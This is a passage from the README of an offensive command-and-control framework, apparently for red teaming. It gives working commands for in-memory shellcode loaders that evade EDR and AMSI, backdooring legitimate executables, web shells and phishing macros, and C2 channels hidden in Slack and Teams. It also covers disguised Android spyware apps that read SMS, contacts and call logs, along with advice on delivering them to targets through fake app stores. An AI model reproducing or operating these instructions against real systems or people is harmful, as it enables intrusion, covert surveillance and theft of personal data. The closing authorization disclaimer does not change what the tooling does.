ExecStart=/path/to/phantom/build/phantom-server --config configs/server.yaml --headless --mode web
Restart=on-failure
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF
sudo systemctl daemon-reload && sudo systemctl enable --now phantom-server
```

---

## C2-Tunneled SOCKS5 Proxy

Route traffic through compromised agents into internal networks using proxychains:

```bash
# From Phantom CLI
phantom > interact <agent>
phantom [agent] > socks start 1080

# Or from the Web UI: Terminal tab → "SOCKS Proxy" button

# Configure proxychains
echo 'socks5 127.0.0.1 1080' >> /etc/proxychains4.conf

# Scan internal networks through the agent
proxychains nmap -sT -Pn 10.10.20.0/24

# SSH to internal hosts
proxychains ssh admin@10.10.20.10

# Access internal web apps
proxychains curl http://10.10.20.30:8080
```

---

## Shellcode Loader & Staged Delivery

Generate tiny loaders (~30KB) that download and execute the agent entirely in-memory — nothing touches disk:

```bash
# From API:
curl -X POST http://localhost:3000/api/payload/loader \
  -H "Content-Type: application/json" \
  -d '{"listener_url":"http://YOUR-IP:8080","loader_type":"syscall"}'
```

| Loader Type | Size | Description |
|------------|------|-------------|
| `syscall` | ~30KB | Direct API loader with anti-sandbox (most stealthy) |
| `dll` | ~25KB | DLL sideload — rename to version.dll, place with Teams/Slack/Chrome |
| `hollowing` | ~35KB | Process hollowing — injects into suspended svchost.exe |
| `fiber` | ~28KB | Windows Fiber execution — avoids thread-based detection |

**How it works:** C2 encrypts agent with AES-256 → tiny loader downloads encrypted blob → decrypts in-memory → executes. Agent never touches disk, EDR can't scan it.

---

## Binary Backdooring

Inject the Phantom agent into any legitimate executable:

```bash
# From CLI
phantom > backdoor /path/to/putty.exe http://YOUR-C2:8080

# From Web UI: Payloads tab → Binary Backdoor panel

# From API
curl -X POST http://localhost:3000/api/payload/backdoor/binary \
  -H "Content-Type: application/json" \
  -d '{"input":"/path/to/app.exe","listener_url":"http://YOUR-C2:8080"}'
```

Supported backdoor types: DLL sideloading, LNK shortcuts, installer wrappers, service DLLs, registry persistence, scheduled tasks, WMI events (fileless), Office templates, startup folder, Linux bashrc.

---

## External C2 (ExC2) Channels

Phantom supports a plugin interface for third-party transport modules. ExC2 channels allow agents to receive tasks via services like Slack, Microsoft Teams, GitHub Gists, and DNS-over-HTTPS — transports that often bypass corporate egress controls blocking direct HTTP/HTTPS.

### CLI Commands

```
phantom > exchannel list                  # List registered channels + status
phantom > exchannel start slack           # Start polling a channel
phantom > exchannel stop slack            # Stop a channel
```

### Web UI API

```
GET  /api/exchannel/list           — list all channels with running status
POST /api/exchannel/start          — body: {"name":"slack"}
POST /api/exchannel/stop           — body: {"name":"slack"}
```

### Registering a Slack ExC2 Channel (PoC)

```go
import "github.com/phantom-c2/phantom/internal/exchannel"

ch := exchannel.NewSlackChannel(
    "xoxb-your-bot-token",         // Slack bot token
    "C0123456789",                  // Slack channel ID
    "https://hooks.slack.com/...",  // Incoming webhook (optional)
)
srv.RegisterExChannel(ch)
```

**Message format used by agents:** `[PHANTOM:<agentID>:<base64-payload>]`

**Setup:** Create a Slack app at api.slack.com/apps with `chat:write` and `channels:history` bot scopes, install to workspace, and invite the bot to a private channel.

### Implementing Custom Channels

Any struct implementing `exchannel.Channel` can be registered:

```go
type Channel interface {
    Name() string
    Start(ctx context.Context) error
    Stop() error
    Send(agentID string, payload []byte) error
    Recv(ctx context.Context) (agentID string, payload []byte, err error)
    IsRunning() bool
}
```

---

## Donut Shellcode Generation

Convert the Windows agent EXE to position-independent shellcode (PIC) for process injection without touching disk.

### Prerequisites

```bash
go install github.com/wabzsy/gonut/cmd/donut@latest
# or: pip3 install donut-shellcode
```

### Generate via Make

```bash
make agent-shellcode LISTENER_URL=https://your-c2.com:443
# Output: build/agents/phantom-agent_windows_amd64.bin
# Flags: -a 2 (x64)  -b 1 (bypass AMSI/ETW)  -e 3 (entropy)  -z 2 (aPLib compress)
```

### Generate via Web UI / API

`POST /api/payload/shellcode` — body: `{"arch": "x64"}`. Requires the Windows EXE to be built first.

### Programmatic

```go
result, err := payloads.GenerateShellcodeFromAgent("build")
// result.Path → "build/agents/phantom-agent_windows_amd64.bin"
```

Compatible with PhantomImplant loaders (VirtualAlloc+CreateThread, process hollowing, Early Bird APC).

---

## Payload Generation

### From the Phantom CLI

```
phantom > generate aspx https://your-c2.com:443
[+] Payload generated: build/payloads/update.aspx
[*] Upload to target web server, then access with:
  curl -X POST -H 'X-Debug-Token: <token>' -d 'data=whoami' <url>

phantom > generate php https://your-c2.com:443
phantom > generate jsp https://your-c2.com:443
phantom > generate powershell https://your-c2.com:443
phantom > generate bash https://your-c2.com:443
phantom > generate python https://your-c2.com:443
phantom > generate hta https://your-c2.com:443
phantom > generate vba https://your-c2.com:443
```

| Payload | Platform | Description |
|---------|----------|-------------|
| `aspx` | IIS/ASP.NET | Token-protected web shell with 404 decoy |
| `php` | Apache/Nginx | Multi-fallback execution (5 methods) |
| `jsp` | Tomcat/Java | Cross-platform web shell |
| `powershell` | Windows | Download & execute stager |
| `bash` | Linux | curl/wget stager |
| `python` | Cross-platform | SSL-capable stager |
| `hta` | Windows | Phishing payload (base64 PS cradle) |
| `vba` | Windows | Office macro (AutoOpen) |

---

## Mobile Payloads (Android + iOS)

### Quick Start — Standalone APK Builder (No Gradle / No Android Studio Project)

The fastest path to a working Android C2 agent. Uses raw SDK tools (`aapt`, `d8`, `apksigner`) — no Gradle project, no Android Studio build chain. Requires only the Android SDK and a JDK.

```bash
# Step 1: Edit the C2 callback URL in the build script
#   Open payloads/android/build_apk.sh and set:
#   C2_URL="http://YOUR-C2-IP:8080"

# Step 2: Build the APK (on any host with Android SDK installed)
bash payloads/android/build_apk.sh

# Step 3: Install on target device
adb install /tmp/phantom.apk

# Step 4: Launch (app hides immediately — foreground service starts)
adb shell am start -n com.android.systemupdate/.MainActivity

# Step 5: Verify in Phantom Web UI or CLI
#   The agent registers via /api/v1/mobile/register
#   and checks in every 10s via /api/v1/mobile/checkin

# Step 6: Send commands from the Web UI (http://localhost:3000)
#   Or from the command line:
python3 phantom_cli.py <agent-name> shell "whoami"
python3 phantom_cli.py <agent-name> shell "id"
python3 phantom_cli.py <agent-name> shell "ls /sdcard/"
python3 phantom_cli.py <agent-name> shell "content query --uri content://sms"
python3 phantom_cli.py <agent-name> shell "content query --uri content://contacts/phones"
```

**What the APK does:**
- Disguised as "System Update" with invisible launcher (Theme.NoDisplay)
- Foreground service with notification — survives Android 8+ background execution limits
- Boot persistence via BroadcastReceiver
- Permissions: Internet, Location, Camera, Mic, Contacts, SMS, Call Log, Storage, Phone State
- Calls back to Phantom's mobile REST API (`/api/v1/mobile/register` + `/api/v1/mobile/checkin`)
- Executes shell commands from C2 and returns output

**Requirements:**
- Android SDK with build-tools (aapt, d8, apksigner)
- Java JDK 8+ (javac)
- Target device: Android 5+ (API 21+), x86_64 for emulators

> **Full exploitation guide** with network setup, deployment steps, protocol details, and
> post-exploitation commands: see [`docs/mobile-exploitation-guide.html`](docs/mobile-exploitation-guide.html)
> (render to PDF with `weasyprint docs/mobile-exploitation-guide.html guide.pdf`)

### Quick Start — Via Phantom CLI (App Templates)

```bash
# Generate a fake VPN app with full UI
phantom > generate app vpn-shield https://YOUR-C2-IP:8080

# Build the APK
cd build/payloads/apps/vpn_shield
# Open in Android Studio → Build → Build APK
# Or: gradle assembleRelease

# Deliver to target
# - Send APK via email/message
# - Host on fake app store page
# - QR code linking to download

# When target installs and opens the app
# - They see a legitimate VPN interface
# - Background service starts C2 callback
# - Agent appears in Phantom: "phantom > agents"

# Interact with mobile agent
phantom > interact toxic-cobra
phantom [toxic-cobra] > shell id
phantom [toxic-cobra] > sysinfo
phantom [toxic-cobra] > shell cat /proc/version
```

### Available App Templates (30+)

| Category | Templates |
|----------|-----------|
| Productivity | Calculator, QR Scanner, PDF Viewer, Notes, File Manager |
| Utility | Flashlight, WiFi Analyzer, Battery Saver, Cleaner, Speed Test |
| Security | VPN Shield, Password Manager, Authenticator, Antivirus Pro |
| Finance | Crypto Wallet, Banking App, Expense Tracker |
| Social | Chat Messenger, Video Call, Dating Connect |
| Entertainment | Music Player, Live TV, Game Hub |
| Corporate | Company Portal, HR Self-Service, IT Support |

### What Each App Includes

- **Realistic UI** — category-specific interface (banking dashboard, security shield, etc.)
- **Background C2 service** — survives app close, runs silently
- **Boot persistence** — auto-starts when device reboots
- **Remote shell** — execute commands on the device
- **Device info** — model, OS, manufacturer, device ID
- **Evasion suite** — anti-emulator, anti-debug, anti-Frida, anti-AV, sandbox timing delay

### Other Mobile Payloads

```bash
# Android-specific payloads (stagers + phishing)
phantom > generate android https://YOUR-C2-IP:8080

# iOS-specific payloads (MDM profile + Apple ID phishing)
phantom > generate ios https://YOUR-C2-IP:8080
```

### Mobile Evasion (Auto-Included)

All generated apps automatically include evasion that:
- Detects emulators (Genymotion, Nox, BlueStacks, QEMU)
- Detects security apps (25+ AV/MDM packages)
- Detects Frida instrumentation (3 detection methods)
- Detects debuggers and analysis tools
- Delays C2 callback 60-120s to outlast sandbox analysis
- Stays fully dormant if any analysis is detected

### Mobile Post-Exploitation Commands

Once the agent is registered, send these via the Web UI or CLI:

| Command | Purpose |
|---------|---------|
| `whoami` | Current user (e.g. `u0_a152`) |
| `id` | Full identity + groups (inet, everybody, cache) |
| `getprop ro.product.model` | Device model |
| `getprop ro.build.version.release` | Android version |
| `settings get secure android_id` | Unique device ID |
| `pm list packages -3` | Third-party installed apps |
| `content query --uri content://sms` | Read SMS messages |
| `content query --uri content://call_log/calls` | Call history |
| `content query --uri content://contacts/phones` | Contact list |
| `dumpsys wifi` | Saved WiFi networks |
| `dumpsys account` | Google accounts on device |
| `dumpsys telephony.registry` | Cell tower info / location |
| `dumpsys battery` | Battery state |
| `ls /sdcard/DCIM/Camera/` | List photos |
| `ls /sdcard/Download/` | List downloads |
| `cat /proc/net/arp` | ARP table (nearby devices) |
| `netstat -tlnp` | Open ports / listening services |

### Mobile C2 REST API

| Endpoint | Method | Purpose |
|----------|--------|---------|
| `/api/v1/mobile/register` | POST | First-time agent registration (JSON) |
| `/api/v1/mobile/checkin` | POST | Periodic check-in — receives tasks, returns results |
| `/api/v1/creds` | POST | Credential harvesting receiver (from phishing pages) |

---

## Configuration

### Server Config (configs/server.yaml)

```yaml
server:
  bind: "0.0.0.0"                 # TUI management interface
  database: "data/phantom.db"
  rsa_private_key: "configs/server.key"
  rsa_public_key: "configs/server.pub"
  default_sleep: 10
  default_jitter: 20

# Only the HTTP listener is enabled by default. Uncomment HTTPS (and run
# 'make certs') or add a ws-c2 listener when you need encrypted/WebSocket C2.
listeners:
#  - name: "default-https"
#    type: "https"
#    bind: "0.0.0.0:443"
#    profile: "default"
#    tls_cert: "configs/server.crt"
#    tls_key: "configs/server-tls.key"

  - name: "fallback-http"
    type: "http"
    bind: "0.0.0.0:8080"
    profile: "default"
```

### WebSocket Listener (ws:// / wss://)

WebSocket transport provides persistent bidirectional connections that look like legitimate browser WS traffic and defeat HTTP request/response correlation analysis.

Supported types: `ws` (plaintext) and `wss` (TLS — supply `tls_cert` + `tls_key`).

```
# Create and start a WS listener from the CLI
phantom > listeners create ws-c2 ws 0.0.0.0:8888
phantom > listeners start ws-c2
```

From the Web UI: select **WebSocket (ws://)** or **WebSocket TLS (wss://)** in the listener type dropdown.

Agent URL format: `ws://C2-IP:8888` or `wss://C2-IP:8889`

### Malleable Profiles

Four built-in profiles in `configs/profiles/`:

- **default.yaml** — Generic API traffic (`/api/v1/status`)
- **microsoft.yaml** — Microsoft 365/Azure (`/common/oauth2/v2.0/token`)
- **cloudflare.yaml** — Cloudflare Workers (`/cdn-cgi/rum`) — includes commented domain fronting example
- **redirector.yaml** — Host-header validation, URI rotation, realistic server headers, and a decoy response (use behind Nginx/Caddy/Cloudflare)

Profile fields: `name`, `register_uri`, `checkin_uri`, `decoy_uris`, `user_agent`, `headers`, `content_type`, `decoy_response`, `front_domain` (SNI override for domain fronting), `host_header` (HTTP Host override for domain fronting).

---

## Web UI

Start the browser dashboard alongside the CLI:

```
phantom > webui
[+] Web UI started: http://127.0.0.1:3000
```

### Web UI Login

The Web UI requires authentication. Default credentials:

```
Username: admin
Password: phantom
```

All pages and API endpoints are protected — no anonymous access.

The default Web UI account (`admin` / `phantom`) is recreated in-memory on
every server start and is not persisted. The CLI's operator account is
separate: it is stored in `configs/.phantom_creds` and created on first CLI
run. Passwords are hashed with bcrypt.

### Web UI Features

- **Dashboard** — real-time stats, beacon graphs, network topology, engagement timer
- **Agents** — card view + table view, rename agents, delete dead agents
- **Listeners** — create, start/stop, save presets, one-click launch
- **Tasks** — full task history with output across all agents
- **Terminal** — colored output, command history, quick-action buttons, SOCKS proxy, sleep control
- **Payloads** — generator with listener preset selector, obfuscation options, auto-download
- **Backdoors** — binary backdoor + 10 persistence types (DLL sideload, WMI, registry, etc.)
- **Files** — OS-adaptive file browser with clickable folders, screenshot/process viewer
- **Credentials** — add/view/remove harvested creds with type tagging
- **Loot** — browse captured output by type (creds, files, screenshots, keylogs)
- **Pivot Map** — canvas network graph showing agents by subnet
- **IOC Dashboard** — tracks files, connections, processes, persistence artifacts
- **Session Replay** — replay any agent's command history with timestamps
- **Templates** — 6 built-in command templates + MITRE ATT&CK mapping + auto-tasks
- **Audit** — operator audit log (who sent what to which agent)
- **Events** — event log + engagement notes
- **Theme** — light/dark mode toggle with persistence

### Web UI API Endpoints

| Endpoint | Method | Description |
|----------|--------|-------------|
| `/login` | GET/POST | Login page and authentication |
| `/logout` | GET | End session |
| `/api/agents` | GET | List all agents |
| `/api/agent/{name}` | GET | Agent detail with task history |
| `/api/agent/remove` | POST | Delete a dead agent |
| `/api/agent/rename` | POST | Rename an agent |
| `/api/listeners` | GET | List all listeners |
| `/api/listener/create` | POST | Create and start a listener |
| `/api/listener/start` | GET | Start a stopped listener |
| `/api/listener/stop` | GET | Stop a running listener |
| `/api/presets` | GET/POST | Manage listener presets |
| `/api/tasks` | GET | All tasks across agents |
| `/api/events` | GET | Event log |
| `/api/cmd` | POST | Send command to an agent |
| `/api/payload/generate` | POST | Generate any payload type |
| `/api/payload/download` | GET | Download generated payload |
| `/api/payload/types` | GET | List available payload types |
| `/api/payload/apps` | GET | List mobile app templates |
| `/api/payload/backdoor` | POST | Generate persistence backdoor |
| `/api/payload/backdoor/binary` | POST | Backdoor an executable |
| `/api/payload/backdoor/types` | GET | List backdoor types |
| `/api/tunnel/start` | POST | Start SOCKS5 tunnel through agent |
| `/api/tunnel/stop` | GET | Stop SOCKS5 tunnel |
| `/api/tunnel/list` | GET | List active tunnels |
| `/api/loot` | GET | Browse all captured loot |
| `/api/templates` | GET/POST | Command templates CRUD |
| `/api/autotasks` | GET/POST | Auto-task configuration |
| `/api/auditlog` | GET | Operator audit log |
| `/api/notes?agent=` | GET/POST | Read/add agent notes |
| `/api/search?q=` | GET | Search all task output |
| `/api/operators` | GET | List online operators |
| `/api/filebrowser` | GET | Request directory listing from agent |
| `/api/screenshot` | GET | Request screenshot from agent |
| `/api/processlist` | GET | Request process list from agent |
| `/api/keys` | GET/POST | Manage API keys for scripting/automation |
| `/api/upload-to-agent` | POST | Upload a file to an agent |
| `/api/taskqueue` | GET/POST | Task queue |
| `/api/payload/history` | GET | Payload build history |
| `/api/payload/history/delete` | POST | Delete a payload history entry |
| `/api/payload/binaries` | GET | List uploaded binaries (for backdooring) |
| `/api/payload/binaries/upload` | POST | Upload a binary to the server |
| `/api/payload/loader` | POST | Generate shellcode loader |
| `/api/bof/catalog` | GET | List the BOF catalog |
| `/api/plugins` | GET | List plugins |
| `/api/transfers` | GET | List file transfers |
| `/api/exchannel/list` | GET | List external C2 channels |
| `/api/exchannel/start` | POST | Start an external C2 channel |
| `/api/exchannel/stop` | POST | Stop an external C2 channel |

### Multi-Operator Support

Multiple pentesters can use the same server simultaneously:
- Each operator logs in with their own credentials
- Agent notes show which operator added them
- `/api/operators` shows who's currently online
- CLI and Web UI can be used at the same time

## Engagement Reporting

```
phantom > report md       # Markdown report with full activity timeline
phantom > report csv      # CSV export of all commands and output
phantom > report all      # Both formats
```

Reports saved to `reports/` with timestamps. Includes: executive summary, per-agent timelines, command output, infrastructure details.

## Webhook Notifications

```
phantom > webhook slack https://hooks.slack.com/services/T.../B.../xxx
phantom > webhook discord https://discord.com/api/webhooks/xxx/yyy
phantom > webhook test
```

Auto-notifies on: new agent registration, agent death, listener events.

## Project Structure

```
phantom/
  cmd/
    server/          Server entrypoint
    agent/           Agent entrypoint (Windows/Linux)
    agent-dll/       Windows DLL agent (rundll32/regsvr32/sideload)
    agent-darwin/    macOS agent
    keygen/          RSA keypair generator
    e2etest/         End-to-end test runner
  internal/
    server/          Core server, config, webhooks, tunnel
    listener/        HTTP/HTTPS/WS/WSS/DNS/TCP listeners + malleable profiles + SMB pipes
    agent/           Agent manager + builder
    task/            Task dispatcher + queues
    crypto/          RSA-2048, AES-256-GCM, key exchange
    protocol/        Wire protocol + msgpack serialization
    db/              SQLite database + repositories
    cli/             CLI shell (readline), tables, reporting
    webui/           Web dashboard (embedded HTML/JS)
    exchannel/       External C2 channels (Slack, Teams, Gist)
    implant/         Agent: shell, file, screenshot, persist, AD, BOF, evasion,
                     token, keylogger, SOCKS, creds, pivot, staging
    payloads/        Payload generator (web shells, stagers, macros, backdoors)
    util/            Shared utilities
  configs/           Server config + malleable profiles
  scripts/           Helper scripts
  docs/              Documentation + screenshots
  Dockerfile         Multi-stage Docker build
  docker-compose.yml One-line deployment
```

---

## Disclaimer

**This tool is designed for authorized red team engagements and security research only.**

Unauthorized access to computer systems is illegal. You are responsible for ensuring you have proper authorization before using this tool. The author accepts no liability for misuse.

Always:
- Obtain written authorization before testing
- Follow your organization's rules of engagement
- Document all activities
- Report findings responsibly

## Author

**phantom-offensive** - [GitHub](https://github.com/phantom-offensive)

## License

BSD 3-Clause License - see [LICENSE](LICENSE) for details.
